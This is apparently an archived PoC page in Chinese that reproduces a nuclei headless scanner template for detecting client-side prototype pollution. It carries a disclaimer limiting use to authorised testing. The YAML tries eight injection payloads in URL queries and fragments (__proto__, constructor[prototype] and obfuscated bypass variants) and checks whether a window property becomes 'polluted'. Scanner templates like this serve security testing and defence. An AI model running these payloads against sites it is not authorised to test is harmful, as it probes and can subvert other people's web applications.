---
title: 'prototype-pollution-check: Prototype Pollution Check'
cve: ''
severity: 中危
type: ''
vendor: ''
product: prototype
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/headless/prototype-pollution-check.yaml
biupoc_url: https://poc.biu.life/ti/o547d6OeGdqRHN6IlvK0rRmM0aRUX3r5fzE_zJhp0-qFY5N70GXZ0RgRZfL_tQ5d_umVZ6tO_NiO_pe2XQ
references:
- https://portswigger.net/web-security/prototype-pollution
- https://developer.mozilla.org/en-US/docs/Web/Security/Attacks/Prototype_pollution
- https://cheatsheetseries.owasp.org/cheatsheets/Prototype_Pollution_Prevention_Cheat_Sheet.html
- https://fast-check.dev/blog/2023/09/21/detect-prototype-pollution-automatically/
- https://blog.vidocsecurity.com/blog/beginners-guide-to-understanding-client-prototype-pollution
- https://www.synack.com/exploits-explained/persisting-through-a-client-side-prototype-pollution/
- https://portswigger.net/burp/documentation/scanner/bchecks/worked-examples/server-side-prototype-pollution
- https://github.com/projectdiscovery/nuclei-templates/blob/main/headless/prototype-pollution-check.yaml
- https://github.com/dwisiswant0/ppfuzz
- https://learn.snyk.io/lesson/prototype-pollution/
---

# prototype-pollution-check: Prototype Pollution Check

> 数据来源：[BiuPoC](https://poc.biu.life/ti/o547d6OeGdqRHN6IlvK0rRmM0aRUX3r5fzE_zJhp0-qFY5N70GXZ0RgRZfL_tQ5d_umVZ6tO_NiO_pe2XQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：prototype
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: prototype-pollution-check

info:
  name: Prototype Pollution Check
  author: pdteam
  severity: medium
  metadata:
    max-request: 8
    verified: true
  tags: headless,vuln

headless:
  - steps:
      - args:
          url: "{{BaseURL}}?constructor[prototype][vulnerableprop]=polluted#constructor[prototype][vulnerableprop]=polluted"
        action: navigate

      - action: waitload

      - action: script
        name: extract1
        args:
          code: |
            () => {
             return window.vulnerableprop
            }
    matchers:
      - type: word
        part: extract1
        words:
          - "polluted"

  - steps:
      - args:
          url: "{{BaseURL}}?constructor.prototype.vulnerableprop=polluted#constructor.prototype.vulnerableprop=polluted"
        action: navigate

      - action: waitload

      - action: script
        name: extract2
        args:
          code: |
            () => {
             return window.vulnerableprop
            }
    matchers:
      - type: word
        part: extract2
        words:
          - "polluted"

  - steps:
      - args:
          url: "{{BaseURL}}?__proto__[vulnerableprop]=polluted#__proto__.vulnerableprop=polluted&__proto__[vulnerableprop]=polluted"
        action: navigate

      - action: waitload

      - action: script
        name: extract3
        args:
          code: |
            () => {
             return window.vulnerableprop
            }
    matchers:
      - type: word
        part: extract3
        words:
          - "polluted"

  - steps:
      - args:
          url: "{{BaseURL}}?__proto__.vulnerableprop=polluted"
        action: navigate

      - action: waitload

      - action: script
        name: extract4
        args:
          code: |
            () => {
             return window.vulnerableprop
            }
    matchers:
      - type: word
        part: extract4
        words:
          - "polluted"

  - steps:
      - args:
          url: "{{BaseURL}}?__pro__proto__to__[vulnerableprop]=polluted"
        action: navigate

      - action: waitload

      - action: script
        name: extract5
        args:
          code: |
            () => {
             return window.vulnerableprop
            }
    matchers:
      - type: word
        part: extract5
        words:
          - "polluted"

  - steps:
      - args:
          url: "{{BaseURL}}?__pro__proto__to__.vulnerableprop=polluted"
        action: navigate

      - action: waitload

      - action: script
        name: extract6
        args:
          code: |
            () => {
             return window.vulnerableprop
            }
    matchers:
      - type: word
        part: extract6
        words:
          - "polluted"

  - steps:
      - args:
          url: "{{BaseURL}}?constconstructorructor[protoprototypetype][vulnerableprop]=polluted"
        action: navigate

      - action: waitload

      - action: script
        name: extract7
        args:
          code: |
            () => {
             return window.vulnerableprop
            }
    matchers:
      - type: word
        part: extract7
        words:
          - "polluted"

  - steps:
      - args:
          url: "{{BaseURL}}?constconstructorructor.protoprototypetype.vulnerableprop=polluted"
        action: navigate

      - action: waitload

      - action: script
        name: extract8
        args:
          code: |
            () => {
             return window.vulnerableprop
            }

    matchers:
      - type: word
        part: extract8
        words:
          - "polluted"
# digest: 490a00463044022019a45f47ab82b37c73a40d6116a659fc7fee313d6385b758458cb99d62a6ba5f022037f136146fdc0b51edd200db9ce11a0936a5f3b48e2442562c5037a57cd0987b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_prototype-pollution-check-prototype-pollution-check.yaml`](../../pocs/2025/2025_prototype-pollution-check-prototype-pollution-check.yaml)


## 参考链接

- https://portswigger.net/web-security/prototype-pollution
- https://developer.mozilla.org/en-US/docs/Web/Security/Attacks/Prototype_pollution
- https://cheatsheetseries.owasp.org/cheatsheets/Prototype_Pollution_Prevention_Cheat_Sheet.html
- https://fast-check.dev/blog/2023/09/21/detect-prototype-pollution-automatically/
- https://blog.vidocsecurity.com/blog/beginners-guide-to-understanding-client-prototype-pollution
- https://www.synack.com/exploits-explained/persisting-through-a-client-side-prototype-pollution/
- https://portswigger.net/burp/documentation/scanner/bchecks/worked-examples/server-side-prototype-pollution
- https://github.com/projectdiscovery/nuclei-templates/blob/main/headless/prototype-pollution-check.yaml
- https://github.com/dwisiswant0/ppfuzz
- https://learn.snyk.io/lesson/prototype-pollution/
